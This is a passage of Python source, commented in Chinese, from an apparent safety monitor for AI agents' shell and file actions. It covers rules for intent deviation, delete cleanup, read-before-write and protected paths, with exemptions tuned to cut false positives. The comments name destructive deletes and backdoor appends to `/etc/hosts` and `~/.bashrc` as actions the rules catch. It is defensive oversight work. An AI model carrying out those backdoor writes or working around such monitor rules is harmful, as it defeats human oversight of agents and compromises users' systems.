        try:
            words = shlex.split(s, posix=True)
        except ValueError:
            words = s.split()
        if not words:
            continue
        head = words[0].rsplit("/", 1)[-1].lower()
        if head == "cd":
            if len(words) > 1:
                cand = words[1].strip().strip("'\"")
                if (
                    cand
                    and not cand.startswith("-")
                    and "$" not in cand
                    and "`" not in cand
                    and ".." not in cand.split("/")
                ):
                    if cand.startswith("/"):
                        current_dir = posixpath.normpath(cand)
                    elif current_dir.startswith("/"):
                        current_dir = posixpath.normpath(posixpath.join(current_dir, cand))
            continue
        if head == "mkdir":
            skip_next = False
            for tok in words[1:]:
                if skip_next:
                    skip_next = False
                    continue
                if tok == "--":
                    continue
                if tok in ("-m", "--mode"):
                    skip_next = True
                    continue
                if tok.startswith("-"):
                    continue
                _add_dir(tok)
            continue
        if head == "unzip":
            for i, tok in enumerate(words[1:], 1):
                if tok == "-d" and i + 1 < len(words):
                    _add_dir(words[i + 1])
                elif tok.startswith("-d") and len(tok) > 2:
                    _add_dir(tok[2:])
                elif tok.startswith("--directory="):
                    _add_dir(tok.split("=", 1)[1])
            continue
        if head == "tar":
            short_opts = "".join(
                t[1:] for t in words[1:]
                if t.startswith("-") and not t.startswith("--")
            )
            extracting = "x" in short_opts or "--extract" in words or "--get" in words
            if not extracting:
                continue
            for i, tok in enumerate(words[1:], 1):
                if tok in ("-C", "--directory") and i + 1 < len(words):
                    _add_dir(words[i + 1])
                elif tok.startswith("--directory="):
                    _add_dir(tok.split("=", 1)[1])
                elif tok.startswith("-C") and len(tok) > 2:
                    _add_dir(tok[2:])
    return generated


def _collect_agent_generated_dirs(
    action_detail: str,
    roots: list[str],
    action_history: list[dict[str, object]] | None = None,
    cwd: str = "",
    session_history: list[dict[str, object]] | None = None,
) -> set[str]:
    """聚合当前命令、本会话历史与跨会话历史里 agent 创建/解压生成的目录。

    不再局限于 in/：只要目录由 agent 自己通过 mkdir/unzip -d/tar -x 生成
    （同命令、本会话历史或调用方提供且覆盖的 session_history），且严格位于
    客户允许根内，就视为可清理的产物；原始输入文件/目录本身不会出现在
    生成集合里，仍由调用方拦截。
    """
    generated: set[str] = set()
    # 当前命令：可用调用方 cwd 解析相对路径（与 rm 解析口径一致）
    generated.update(_extract_agent_generated_dirs(action_detail, start_dir=cwd))
    all_history: list[dict[str, object]] = list(action_history or [])
    for sess in session_history or []:
        if isinstance(sess, dict):
            all_history.extend(
                a for a in (sess.get("action_history") or []) if isinstance(a, dict)
            )
    for action in all_history:
        if not isinstance(action, dict):
            continue
        detail = action.get("action_detail") or action.get("command") or ""
        if isinstance(detail, dict):
            continue
        if not isinstance(detail, str) or not detail:
            continue
        # 历史 cwd 未提供时只认绝对路径/历史命令内部的绝对 cd，避免猜错目录
        hist_cwd = str(action.get("cwd") or "")
        generated.update(_extract_agent_generated_dirs(detail, start_dir=hist_cwd))
    return {
        p for p in generated
        if any(p.startswith(root + "/") for root in roots)
    }


def is_allowed_delete_cleanup(
    action_detail: str,
    roots: list[str],
    action_history: list[dict[str, object]] | None = None,
    cwd: str = "",
    session_history: list[dict[str, object]] | None = None,
) -> bool:
    """整条命令的 rm 目标是否都在客户允许删除根内（L2 意图豁免用）。

    2026-12 客户误报：prompt 是“读取/分析”意图时，L2 会把任务收尾的
    `cd /tmp && rm -rf gitcheck` 判成意图偏离，但客户 policy 明确允许
    /tmp、/opt/sandbox 等目录内清理。这里只校验 rm 段目标，不要求整条命令
    是纯清理（mkdir/printf/git 等伴随命令由各自规则单独判定）。

    保守边界：相对目标必须能用同一条命令串里的绝对 `cd` 解析；含通配/`..`/
    变量/命令替换、或目标不在 roots 严格子路径下、或位于 `in/` 输入目录 →
    一律不豁免（保持 Deny）。
    """
    if not roots or not action_detail:
        return False
    text = action_detail
    if "$" in text or "`" in text:
        return False
    normalized_roots = [r.rstrip("/") for r in roots if r]
    if not normalized_roots:
        return False
    generated_dirs = _collect_agent_generated_dirs(
        text, normalized_roots, action_history=action_history, cwd=cwd,
        session_history=session_history,
    )
    current_dir = ""
    found_rm = False
    for seg in _split_shell_segments(text):
        s = seg.strip()
        if not s:
            continue
        cd_match = re.match(r"^cd\s+(.+)$", s)
        if cd_match:
            candidate = cd_match.group(1).strip().strip("'\"")
            if (
                candidate
                and not candidate.startswith("-")
                and "$" not in candidate
                and "`" not in candidate
            ):
                current_dir = candidate
            continue
        has_rm, targets = _rm_segment_targets(s)
        if not has_rm:
            continue
        if not targets:
            return False
        found_rm = True
        for target in targets:
            t = target.replace("\\", "/").strip("'\"")
            if ".." in t.split("/"):
                return False
            if "*" in t or "?" in t:
                # 允许产物目录内的安全前缀通配清理（`rm -f pv*.png` / `*.png`），
                # 但裸 `*`/`?` 或目录段通配仍拒绝（避免跨目录批量误删）。
                parts = t.split("/")
                if any(("*" in seg or "?" in seg) for seg in parts[:-1]):
                    return False
                base = parts[-1] if parts else ""
                if not base or base.strip("*?") == "":
                    return False
            if not t.startswith("/"):
                if not current_dir.startswith("/"):
                    return False
                t = posixpath.normpath(posixpath.join(current_dir, t))
            else:
                t = posixpath.normpath(t)
            matched_root = next(
                (root for root in normalized_roots if t.startswith(root + "/")),
                None,
            )
            if matched_root is None:
                return False
            rest = t[len(matched_root) + 1:]
            if any(p == "in" for p in rest.split("/") if p):
                # in/ 下只允许删除 agent 自己生成的目录（不限 in/ 之外：
                # 其它允许根下的生成目录同样由上面 roots 校验与生成证据共同放行）。
                if not _is_agent_generated_dir_cleanup(t, normalized_roots, generated_dirs):
                    return False
    return found_rm


#: 工作区临时文件/目录（agent 收尾清理的常见目标）。
_WORKSPACE_TEMP_RE = re.compile(
    r"(?i)(?:^|/)(?:_probe[^/]*|__pycache__|[^/]+\.(?:tmp|part|log|pyc|bak))(?:/|$)"
)


def _is_workspace_temp_cleanup(action_detail: str) -> bool:
    """删除目标全部是工作区内的临时/产物目录。

    2026-12 实测：读/分析任务收尾时 agent 主动清理 out/ 下的 `_probe.txt`、
    `a.tmp`、`__pycache__`、`out_pack`/`out_extracted`，被 read->delete 意图
    规则判成偏离。目标是工作区 out/tmp/work 前缀目录或允许根（/tmp、
    /opt/sandbox、/home/sandbox）下的子路径时，不构成意图偏离；
    通配/`..` 仍不放行。
    """
    # 只拒绝命令替换（`$(...)`/反引号）；awk 的 `$5`、shell 变量 `$f` 是数据。
    if "$(" in action_detail or "`" in action_detail:
        return False
    # 同命令变量赋值（`d=/tmp/x; rm -rf "$d"`）静态展开后再判断；
    # 变量值含命令替换/变量引用的不猜。
    env: dict[str, str] = {}
    for m in re.finditer(
        r"(?<![\w])([A-Za-z_][A-Za-z0-9_]*)=([^\s;&|]+)", action_detail or ""
    ):
        value = m.group(2).strip("'\"")
        if value and "`" not in value:
            if "$" not in value:
                env[m.group(1)] = value
            elif value.startswith(("/tmp/", "/opt/sandbox/", "/home/sandbox/")):
                # `d=/tmp/x/${f%.*}`：变量段静态不确定，但允许根前缀是确定的
                # （`rm -rf "$d"` 的目标必在 /tmp/x 下），按前缀展开。
                env[m.group(1)] = value.split("$", 1)[0]

    def _expand(value: str) -> str:
        for key, val in env.items():
            value = value.replace("${" + key + "}", val).replace("$" + key, val)
        return value

    # 本命令 `mkdir -p <dir>` 自建的目录：其下的绝对路径删除是任务内清理。
    created_dirs = [
        m2.group(1).strip("'\"")
        for m2 in re.finditer(
            r"\bmkdir\s+(?:-\S+\s+)*([^\s;&|]+)", action_detail or ""
        )
    ]
    deleted: list[str] = []
    for seg in _split_shell_segments(action_detail or ""):
        has_rm, targets = _rm_segment_targets(seg.strip())
        if has_rm:
            if not targets:
                return False
            deleted.extend(targets)
    if not deleted:
        return False
    for t in deleted:
        n = _expand(t.replace("\\", "/").strip("'\""))
        if not n or "*" in n or "?" in n or ".." in n.split("/"):
            return False
        parts = [p for p in n.split("/") if p]
        temp_like = any(
            p in ("out", "tmp", "temp", "work", "__pycache__")
            or p.startswith(("out", "tmp", "temp", "work"))
            for p in parts
        )
        if n.startswith("/"):
            # 绝对路径只放行「本命令 mkdir 自建目录」下的删除：
            # `rm -rf /tmp/old`（用户已有目录）仍按意图偏离拦。
            if not any(
                n == d or n.startswith(d.rstrip("/") + "/") for d in created_dirs
            ):
                return False
            if not temp_like:
                return False
            continue
        if not temp_like:
            return False
        if not _WORKSPACE_TEMP_RE.search(n):
            return False
    return True


def _session_written_basenames(
    action_history: list[dict[str, object]] | None, profile=None
) -> set[str]:
    """本会话写过的文件名（basename），用于「删除自建产物」意图豁免。"""
    names: set[str] = set()
    for action in action_history or []:
        if not isinstance(action, dict):
            continue
        at = str(action.get("action_type") or action.get("name") or "").lower()
        detail = action.get("action_detail") or ""
        if isinstance(detail, dict):
            detail = json.dumps(detail, ensure_ascii=False)
        detail = str(detail)
        paths: list[str] = []
        if profile is not None and (
            _is_full_overwrite_tool(at) or _is_precise_edit_tool(at)
        ):
            paths = _declared_write_paths(detail, profile)
        else:
            paths.extend(
                m.group(1) for m in re.finditer(
                    r"(?<![\w>])>{1,2}\s*(?!&)([^\s;&|]+)", detail
                )
            )
            for mm in re.finditer(
                r"(?:^|[;&|]\s*)(?:cp|mv|install)\s+(?:-\S+\s+)*([^;&|]+)", detail
            ):
                toks = mm.group(1).split()
                if toks:
                    paths.append(toks[-1])
            # 内联脚本生成产物（`python3 - <<EOF … to_excel('out/x.xlsx')`）：
            # 历史 bash 动作里有写文件迹象时，把命令里出现的路径名记为产物名。
            if re.search(
                r"to_(?:excel|csv|json|parquet)|savefig|\.save\s*\(|"
                r"open\s*\([^)]*['\"]w|write\s*\(|(?<![\w>])>{1,2}\s*(?!&)",
                detail,
            ):
                paths.extend(
                    m.group(0)
                    for m in re.finditer(
                        r"[A-Za-z0-9_./~-]*[\w-]+\.[A-Za-z0-9]{1,8}", detail
                    )
                )
        for p in paths:
            b = str(p).replace("\\", "/").rstrip("/").rsplit("/", 1)[-1].strip("'\"")
            if b and b not in (".", ".."):
                names.add(b)
    return names


def _is_self_created_cleanup(
    action_detail: str,
    action_history: list[dict[str, object]] | None = None,
    profile=None,
) -> bool:
    """删除的是本命令/本会话自己创建的文件（`touch out/.probe && ... && rm out/.probe`）。

    2026-12 实测误报：agent 用 `touch out/.probe && echo writable && rm out/.probe`
    验证工作区可写；以及删除自己刚生成的 out/*.xlsx 中间产物。删除目标全部是
    本命令创建或本会话写过的文件时，不构成意图偏离。
    保守边界：通配/`..`、绝对路径不在临时目录、或 basename 不在会话写过的清单里
    → 不放行。
    """
    created: set[str] = set()
    deleted: list[str] = []
    for seg in _split_shell_segments(action_detail or ""):
        s = seg.strip()
        if not s:
            continue
        m = re.match(r"^touch\s+(.+)$", s)
        if m:
            for tok in m.group(1).split():
                if not tok.startswith("-"):
                    created.add(tok.strip("'\""))
        for mm in re.finditer(r"(?:^|[\s;&|])>{1,2}\s*([^\s;&|]+)", s):
            created.add(mm.group(1).strip("'\""))
        has_rm, targets = _rm_segment_targets(s)
        if has_rm:
            if not targets:
                return False
            deleted.extend(targets)
    if not deleted:
        return False

    def _norm(p: str) -> str:
        p = p.replace("\\", "/").strip("'\"")
        while p.startswith("./"):
            p = p[2:]
        return p

    created_norm = {_norm(x) for x in created}
    session_names = _session_written_basenames(action_history, profile)
    for t in deleted:
        n = _norm(t)
        if not n or "*" in n or "?" in n or ".." in n.split("/"):
            return False
        if n in created_norm:
            continue
        if session_names:
            if n.startswith("/") and not n.startswith(("/tmp/", "/var/tmp/", "/dev/shm/")):
                return False
            if n.rsplit("/", 1)[-1] in session_names:
                continue
        return False
    return True


def _command_reads_target(action_detail: str, path: str) -> bool:
    """当前命令是否在同一动作里读取了该目标（read-modify-write 脚本）。

    内联脚本 `s=open('build_toc.py').read(); …; open('build_toc.py','w').write(s)`
    的读发生在脚本内部，RBW 的 shell 层历史看不到 → 判「未读先写」。同一命令
    里已有读证据时不算未读（读后写是正常修改；敏感路径仍由 L1 独立拦）。
    """
    base = os.path.basename(path)
    if len(base) < 3:
        return False
    b = re.escape(base)
    if re.search(
        rf"open\s*\(\s*['\"][^'\"]*{b}['\"][^)]*\)\s*\.\s*(?:read|readlines)\s*\(",
        action_detail,
    ):
        return True
    # 只认真正的读命令；sed -i / awk 可原地写，不能当读证据。
    # `[^\n;&|<>]*` 遇到重定向符即停，避免把 `cat in > out` 的写目标当读。
    if re.search(
        rf"(?:^|[;&|]\s*)(?:cat|head|tail|less|more|grep|wc|sort|uniq|cut|tr|"
        rf"md5sum|sha\d+sum|nl|tac|xxd|od|strings)\s+[^\n;&|<>]*{b}",
        action_detail,
    ):
        return True
    # 输入重定向 `< file`（`wc -l < /tmp/devs.txt`）同样是读。
    if re.search(rf"<\s*[^\s;&|<>]*{b}", action_detail):
        return True
    return False


def _intent_categories(text: str) -> set[str]:
    """从 prompt 文本提取意图类别（read/write/delete，可多选）。

    同一个词只要有一次**非否定**出现就计入；全部被否定则不计。
    例：\"不要修改，只分析\" → 只有 read；\"不只分析，还要修改\" → read+write。
    """
    t = (text or "").lower()
    out: set[str] = set()
    for cat, kws in _INTENT_CATEGORIES.items():
        for kw in kws:
            needle = kw.lower()
            start = 0
            while True:
                idx = t.find(needle, start)
                if idx < 0:
                    break
                if not _intent_keyword_negated(t, idx):
                    out.add(cat)
                    break
                start = idx + len(needle)
            if cat in out:
                break
    return out


def _declared_write_paths(action_detail_raw: str, profile: "OSProfile", tool: str = "") -> list[str]:
    """单文件写工具：只返回工具声明的那一个写目标路径。

    优先级：QwenPaw / Deep Agents 的「首行路径 + 正文」格式 >
    OpenDesk 文本格式（`写入文件: <path>`）> JSON 参数键
    （file_path/filePath/path）> 第一个可提取路径（裸路径 / `write /path`）。
    content 正文里出现的其他路径一律不返回。
    """
    declared = split_path_body(action_detail_raw, single_file=is_single_file_tool(tool))
    if declared:
        return [declared[0]]
    m = _DECLARED_WRITE_PATH_RE.search(action_detail_raw)
    if m:
        return [m.group(1)]
    m = _DECLARED_WRITE_PATH_JSON_RE.search(action_detail_raw)
    if m:
        return [m.group(1)]
    return profile.extract_file_paths(action_detail_raw)[:1]


def _current_write_targets(
    action_type: str,
    action_detail_raw: str,
    profile: "OSProfile",
    cwd: str = "",
) -> list[str]:
    """当前动作声明的写目标（仅用于「本会话自建产物」意图豁免）。

    覆盖 write/edit 工具、shell `>`/`>>`、cp/install 目标、sed -i 目标；
    不做危险判定，只提取路径。
    """
    at = (action_type or "").lower()
    text = action_detail_raw or ""
    targets: list[str] = []
    if _is_full_overwrite_tool(at) or _is_precise_edit_tool(at):
        targets.extend(_declared_write_paths(text, profile))
    else:
        for m in re.finditer(r"(?<![\w>])>{1,2}\s*(?!&)([^\s;&|]+)", text):
            targets.append(m.group(1).strip().strip("'\""))
        for m in re.finditer(
            r"(?:^|[;&|]\s*)(?:cp|install)\s+(?:-\S+\s+)*([^;&|]+)", text
        ):
            toks = [t for t in m.group(1).split() if not t.startswith("-")]
            if len(toks) >= 2:
                targets.append(toks[-1].strip("'\""))
        for m in re.finditer(
            # 引号内的 `;`（`sed -i 's/var x = 120;/.../'`）是程序文本，
            # 不是命令分隔符；否则参数被截断、`120` 被当写目标（2026-12 模拟实测）。
            r"(?:^|[;&|]\s*)sed\s+((?:[^;&|'\"]|'[^']*'|\"[^\"]*\")*)",
            text, re.IGNORECASE,
        ):
            toks = m.group(1).split()
            # sed 的最后一个非选项参数就是编辑目标；表达式/选项不是写目标。
            for tok in reversed(toks):
                tok = tok.strip().strip("'\"")
                if tok and not tok.startswith("-"):
                    targets.append(tok)
                    break
    out: list[str] = []
    seen: set[str] = set()
    for target in targets:
        if not target or target.startswith("&") or target == "/dev/null":
            continue
        normalized = _normalize_path_for_compare(target, cwd)
        if normalized and normalized not in seen:
            seen.add(normalized)
            out.append(normalized)
    return out


def _is_session_artifact_overwrite(
    action_type: str,
    action_detail_raw: str,
    action_history: list[dict[str, object]] | None,
    profile: "OSProfile",
    cwd: str = "",
) -> bool:
    """覆盖写的是本会话自己创建的临时/输出产物（不是用户已有文件）。

    2026-12 实测误报：prompt 要求“只分析、不写报告”，agent 先写
    /tmp/extract.py，再修正脚本/重跑，覆盖目标存在且 prompt 含“不要写”，
    L2 仍按 read->overwrite 判意图偏离。只在目标位于 /tmp（或客户允许的
    临时根）且 basename 出现在本会话写记录中时放行；用户文件仍拦。
    """
    names = _session_written_basenames(action_history, profile)
    if not names:
        return False
    targets = _current_write_targets(action_type, action_detail_raw, profile, cwd)
    if not targets:
        return False
    temp_roots = ("/tmp", "/var/tmp", "/dev/shm")
    cwd_norm = _normalize_path_for_compare(cwd, "") if cwd else ""
    for target in targets:
        in_temp_root = any(
            target == root or target.startswith(root + "/") for root in temp_roots
        )
        in_workspace_temp = False
        if not in_temp_root and cwd_norm and _path_is_same_or_under(target, cwd_norm):
            rel = target[len(cwd_norm):].lstrip("/")
            in_workspace_temp = any(
                part in ("out", "output", "tmp", "temp", "work", "build", "dist")
                for part in rel.split("/")[:-1]
            )
        if not (in_temp_root or in_workspace_temp):
            return False
        if os.path.basename(target) not in names:
            return False
    return True


#: 任务产物目录段：写/覆盖这里属于交付结果，不是“危险修改”。
_OUTPUT_DIR_SEGMENTS = frozenset({
    "result", "results", "output", "outputs", "out", "work", "workdir",
})


#: 图片/截图类任务产物后缀：mv 源文件是图片时不要求先读（移动整理产物，
#: 内容不丢失；2026-12 客户误报：agent-browser 截图后 mv 到 result/ 被 RBW 拦）。
_IMAGE_ARTIFACT_EXT_RE = re.compile(
    r"\.(?:png|jpe?g|gif|webp|bmp|svg|ico|heic|tiff?)$", re.IGNORECASE,
)


def _is_allowed_result_overwrite(
    action_type: str,
    action_detail_raw: str,
    profile: "OSProfile",
    cwd: str = "",
    policy=None,
) -> bool:
    """覆盖写目标是客户允许根下的任务产物目录（不是输入源/用户文件）。

    2026-12 客户误报：分析类 prompt 下 agent 把统计/报表写到
    `/opt/sandbox/file/result/...`，被 read->overwrite / delete->overwrite
    判意图偏离；写产物是任务交付，不是危险修改。只对带客户 policy
    （allowed_delete_roots）的场景生效，且保护 `in/` 输入目录与根目录外路径。
    """
    roots = list(getattr(policy, "allowed_delete_roots", []) or [])
    if not roots:
        return False
    normalized_roots = [r.rstrip("/") for r in roots if r]
    if not normalized_roots:
        return False
    targets = _current_write_targets(action_type, action_detail_raw, profile, cwd)
    if not targets:
        return False
    for target in targets:
        t = target.replace("\\", "/")
        root = next(
            (r for r in normalized_roots if t.startswith(r + "/")),
            None,
        )
        if root is None:
            return False
        rest_segments = [s for s in t[len(root) + 1:].split("/") if s]
        if not any(seg in _OUTPUT_DIR_SEGMENTS for seg in rest_segments):
            return False
        if any(seg == "in" for seg in rest_segments):
            return False
    return True


def _normalize_path_for_compare(path: str, cwd: str) -> str:
    """把路径归一化成可比较的绝对路径。

    - `~` 展开；
    - 相对路径按**调用方 cwd** 解析（不能用引擎进程 cwd：OpenDesk 的 filemgr
      路径相对 workspace，AgentMoss 进程的 cwd 与它无关）；
    - 折叠 `//` 与 `/./`（normpath）；
    - **保留大小写**：Linux 大小写敏感，调用方误传小写路径不能当真实路径
      （历史 bug：整段 action_detail 先 lower 再 os.path.exists，大写文件永远
      被判成「不存在 = 新建」→ read_before_write 对大写路径完全失效）。
    """
    if not path:
        return path
    expanded = os.path.expanduser(path)
    if not os.path.isabs(expanded) and cwd:
        expanded = os.path.join(cwd, expanded)
    return os.path.normpath(expanded)


def _path_is_same_or_under(path: str, base: str) -> bool:
    """路径相同或位于 base 目录之下（带目录分隔符边界，避免 /tmp/a 匹配 /tmp/ab）。"""
    if not path or not base:
        return False
    if path == base:
        return True
    return path.startswith(base.rstrip(os.sep) + os.sep)


#: 追加豁免的例外：系统目录 / 家目录隐藏配置里的追加仍要求先读。
#: 依据：普通文件追加不破坏原内容（业界 append 通常不要求先读），但
#: `>> /etc/hosts`、`>> ~/.bashrc` 是典型后门写法，不能一起放。
_PROTECTED_WRITE_PREFIXES: tuple[str, ...] = tuple(
    _LOGIC_RULES.get("protected_write_prefixes") or ()
)
_PROTECTED_HOME_ENTRIES: frozenset[str] = frozenset(
    _LOGIC_RULES.get("protected_home_entries") or ()
)
#: 日志/临时文件的追加不算“受保护写入”，不要求先读。
_LOG_APPEND_SAFE_RE = re.compile(
    r"\.log(?:\.[0-9]+)?$|^/var/log/|^/var/tmp/|^/tmp/",
    re.IGNORECASE,
)

#: 追加重定向 `>>` 的目标（区别于 `>` 覆盖；排除 `>>>` 与 `>&`）。
_APPEND_REDIRECT_RE = re.compile(
    r"(?<!>)>{2}(?!>)\s*(?!&)(?:'([^']+)'|\"([^\"]+)\"|([^\s;|&><'\"]+))"
)
#: OpenDesk writeFile append 模式在 command 里的标记 / JSON 参数。
_APPEND_MODE_RE = re.compile(
    r"\(\s*追加\s*\)|（\s*追加\s*）|\"mode\"\s*:\s*\"append\"", re.IGNORECASE
)


def _is_protected_append_path(path: str) -> bool:
    """追加写是否仍要求先读：日志/临时目录的追加是正常记录，不要求先读。

    普通追加本来就不要求先读（RBW-4）；历史实现把所有 `/var/`、`/opt/`
    等受保护前缀都当例外，导致 `echo done >> /var/tmp/app.log` 被误报
    （2026-12 专项）。`/etc/hosts`、`~/.bashrc`、`/var/spool/cron` 等
    后门/配置位置仍保持要求。
    """
    if _LOG_APPEND_SAFE_RE.search(path or ""):
        return False
    return _is_protected_write_path(path)


def _is_protected_write_path(path: str) -> bool:
    """受保护写入位置：系统目录 / 家目录隐藏配置。追加到这些位置仍要求先读。"""
    if not path:
        return False
    if any(path.startswith(p) for p in _PROTECTED_WRITE_PREFIXES):
        return True
    home = os.path.expanduser("~")
    if home and home != "~" and (path == home or path.startswith(home + os.sep)):
        rel = path[len(home):].lstrip(os.sep)
        first = rel.split(os.sep)[0] if rel else ""
        return first in _PROTECTED_HOME_ENTRIES
    return False


#: 可执行脚本扩展名：本会话写入后又被执行过的脚本，其同目录产物视为会话生成
#: （见 RBW-11 / ``_is_script_generated_target``）。
_SCRIPT_FILE_RE = re.compile(
    r"\.(?:py|pyw|sh|bash|zsh|js|mjs|cjs|ts|pl|rb|php|ps1|bat|cmd)$", re.IGNORECASE
)


def _is_script_generated_target(
    path: str,
    written_scripts: list[tuple[str, str, int]],
    shell_runs: list[tuple[int, str]],
) -> bool:
    """目标是否是「本会话自己写脚本、脚本自己生成」的产物（RBW-11）。

    RBW 只追踪工具层的读/写：脚本经 shell 执行后生成的文件，引擎看不到写事件，
    后续覆盖/编辑该文件会被判「未读」误报（2026-11 鸿蒙实测：agent 自己写
    ``gen_depreciation.py`` 并执行，生成 ``折旧表.csv`` 后 writeFile 覆盖被拦）。

    全部满足才豁免（任何一条不满足都维持 RBW 要求）：
    1. 目标 basename 至少 3 个字符（避免 ``a``/``x`` 这类宽匹配）；
    2. 历史里有**整文件覆盖写**的脚本文件（.py/.sh/.js/...），且与目标**同目录**；
    3. 写脚本的内容里出现目标 basename（脚本按名生成/输出该文件）；
    4. 脚本写入**之后**，历史里有 shell 动作执行过它（命令文本含脚本 basename）。

    受保护路径（系统目录 / 家目录隐藏配置）由调用方排除；本函数只判「是不是
    会话自产」。RBW 是工作流防护而非安全边界（RBW-8），敏感路径/危险命令仍由
    L1/敏感路径规则独立判定。
    """
    base = os.path.basename(path)
    if len(base) < 3:
        return False
    target_dir = os.path.dirname(path)
    if not target_dir:
        return False
    for script_path, script_detail, script_idx in written_scripts:
        same_dir = os.path.dirname(script_path) == target_dir
        # 同目录脚本看 basename；目录不同的脚本必须显式写出目标完整路径，
        # 才认定是「脚本自己生成该产物」（如 OUT='/…/out/目录.docx'）。
        if not same_dir and path not in script_detail:
            continue
        if base not in script_detail:
            continue
        script_name = os.path.basename(script_path)
        if not script_name:
            continue
        if any(
            run_idx > script_idx and script_name in command
            for run_idx, command in shell_runs
        ):
            return True
    return False


def _history_command_text(hist_detail_raw: str) -> str:
    """历史动作的「命令文本」：JSON 参数取 command/cmd 字段，否则原样。

    OpenDesk 的 action_history 把工具参数以 args JSON 落库（`{"command": "..."}`），
    直接把整段 JSON 当 shell 命令做段首词判断会永远不命中。
    """
    text = hist_detail_raw.strip()
    if text.startswith("{"):
        try:
            obj = json.loads(text)
            if isinstance(obj, dict):
                for key in ("command", "cmd"):
                    value = obj.get(key)
                    if isinstance(value, str) and value.strip():
                        return value
        except Exception:  # noqa: BLE001 — 非法 JSON 按原文处理
            pass
    return hist_detail_raw


_INLINE_WRITE_OPEN_RE = re.compile(
    r"""open\s*\(\s*(['"])([^'"\n]{1,300})\1\s*,\s*(?:mode\s*=\s*)?(['"])([^'"\n]*[wax+][^'"\n]*)\3"""
)
#: Path(...).write_text(...) / write_bytes(...)
_INLINE_PATH_WRITE_RE = re.compile(
    r"""Path\s*\(\s*(['"])([^'"\n]{1,300})\1\s*\)\s*\.\s*(?:write_text|write_bytes)\s*\(*"""
)
#: 常见写出方法：PIL/pptx .save、matplotlib savefig、pandas to_*、node fs.writeFileSync 等。
#: 只取「字面量路径」；f-string/变量等动态路径不猜（G-6）。
_INLINE_METHOD_WRITE_RE = re.compile(
    r"""\.(?:save|savefig|to_csv|to_excel|to_json|to_parquet|to_pickle|to_feather|to_hdf|"""
    r"""writeFileSync|writeFile|appendFileSync|appendFile)\s*\(\s*(['"])([^'"\n]{1,300})\1"""
)


def _clean_inline_script_for_write_scan(code: str) -> str:
    """去掉整行注释，避免注释里的 open(...,'w') 被当成真实写目标。"""
    return re.sub(r"(?m)^\s*#.*$", "", code)


def _inline_script_write_targets(code: str) -> list[str]:
    """从内联脚本代码中提取**真实写调用**的字面量目标。

    只认写语义调用（open 写模式 / Path.write_text / .save / savefig / to_excel /
    writeFileSync 等），绝不把普通字符串常量（`REG = "/usr/share/fonts/..."`）或
    `ImageFont.truetype(REG, ...)` 这类只读调用当成写目标。
    """
    if not code:
        return []
    cleaned = _clean_inline_script_for_write_scan(code)
    out: list[str] = []
    for regex in (_INLINE_WRITE_OPEN_RE, _INLINE_PATH_WRITE_RE, _INLINE_METHOD_WRITE_RE):
        for m in regex.finditer(cleaned):
            p = m.group(2).strip()
            if not p or any(ch in p for ch in "$`{}") or ".." in p.split("/"):
                continue
            out.append(p)
    return list(dict.fromkeys(out))


def _inline_script_written_paths(command: str) -> list[str]:
    """从内联脚本命令（python -c / heredoc、node -e / heredoc）提取写目标。

    2026-12 模拟实测：agent 用 `python3 <<'PY' ... open('out/summary.md','w')`
    生成产出，随后 edit 该文件；RBW 看不到 heredoc 内部的写，判「未读先写」。
    只提取字面量路径；变量/`..`/解析失败不猜（不影响其它判定）。
    """
    if not command or not re.search(r"(?:python[0-9.]*|node(?:js)?)\b", command):
        return []
    return _inline_script_write_targets(command)


#: 非 shell 解释器 heredoc（python/node/perl/ruby/php/lua）：正文是代码，不是 shell 命令。
#: bash/sh/zsh/dash heredoc 正文本身是 shell 脚本，不在 RBW 中按代码剥离。
_NON_SHELL_HEREDOC_LINE_RE = re.compile(
    r"\b(?:python[0-9.]*|node(?:js)?|perl[0-9.]*|ruby[0-9.]*|php[0-9.]*|lua)\b"
    r"[^\n]*?<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1",
    re.IGNORECASE,
)


def _split_non_shell_heredocs(command: str) -> tuple[str, list[str]]:
    """把非 shell 解释器 heredoc 正文从 shell 文本中剥离，并返回正文列表。

    RBW 需要两种视图：
    - shell 视图：heredoc 正文替换为空白行（命令行头保留，含 `<<EOF > out.log`
      这类真实 shell 重定向），避免把 Python 的 `if x > maxw`、字符串常量、
      普通赋值当成 shell 重定向/写目标；
    - 代码视图：原样保留正文，交给 `_inline_script_write_targets` 只提取真实
      写调用的字面量目标。
    bash/sh 等 shell heredoc 正文会执行 shell，不在本函数剥离。
    """
    if "<<" not in command:
        return command, []
    lines = command.splitlines(keepends=True)
    shell_lines: list[str] = []
    bodies: list[str] = []
    i = 0
    while i < len(lines):
        line = lines[i]
        m = _NON_SHELL_HEREDOC_LINE_RE.search(line)
        if not m:
            shell_lines.append(line)
            i += 1
            continue
        delimiter = m.group(2)
        # 保留命令行头（可能带 shell 重定向），只遮蔽正文与结束标记
        shell_lines.append(line)
        i += 1
        body_lines: list[str] = []
        while i < len(lines):
            cur = lines[i]
            if cur.strip() == delimiter:
                shell_lines.append("\n" if cur.endswith("\n") else "")
                i += 1
                break
            body_lines.append(cur)
            shell_lines.append("\n" if cur.endswith("\n") else "")
            i += 1
        bodies.append("".join(body_lines))
    return "".join(shell_lines), bodies


# ==================== RBW 写目标提取辅助（2026-12 误报审计） ====================
# 重定向写目标：> 或 >> 后紧跟文件路径（裸路径/引号路径，排除 >& fd）。
_RBW_REDIRECT_TARGET_RE = re.compile(
    r">{1,2}\s*(?!&)(?:'(/[^']+)'|\"(/[^\"]+)\"|(/[^\s;|&><'\"]+))"
)


def _rbw_redirect_write_targets(seg: str) -> list[str]:
    """只提取段内的重定向写目标（不把命令参数路径当写目标）。"""
    seg_unquoted = re.sub(
        r">{1,2}\s*(['\"])([~./][^'\"]+)\1",
        lambda m: ">" + m.group(2),
        seg,
    )
    seg_no_devnull = _DEVNULL_REDIRECT_RE.sub("", seg_unquoted)
    seg_no_quotes = re.sub(r"'[^']*'|\"[^\"]*\"", "", seg_no_devnull)
    return [
        t[0] or t[1] or t[2]
        for t in _RBW_REDIRECT_TARGET_RE.findall(seg_no_quotes)
        if t[0] or t[1] or t[2]
    ]


def _rbw_curl_wget_output_targets(seg: str, first_word: str) -> list[str]:
    """提取 curl -o/--output、wget -O/-o/--output-document 的显式输出文件。"""
    if first_word == "curl":
        # curl 的 -O 无参数（按 URL 命名落盘），不能把后面的 URL 当输出路径
        opt_re = re.compile(
            r"""(?:^|\s)(?:-o|--output)(?:=|\s+)(['\"]?)([^\s;|&'\"]+)\1"""
        )
    else:
        opt_re = re.compile(
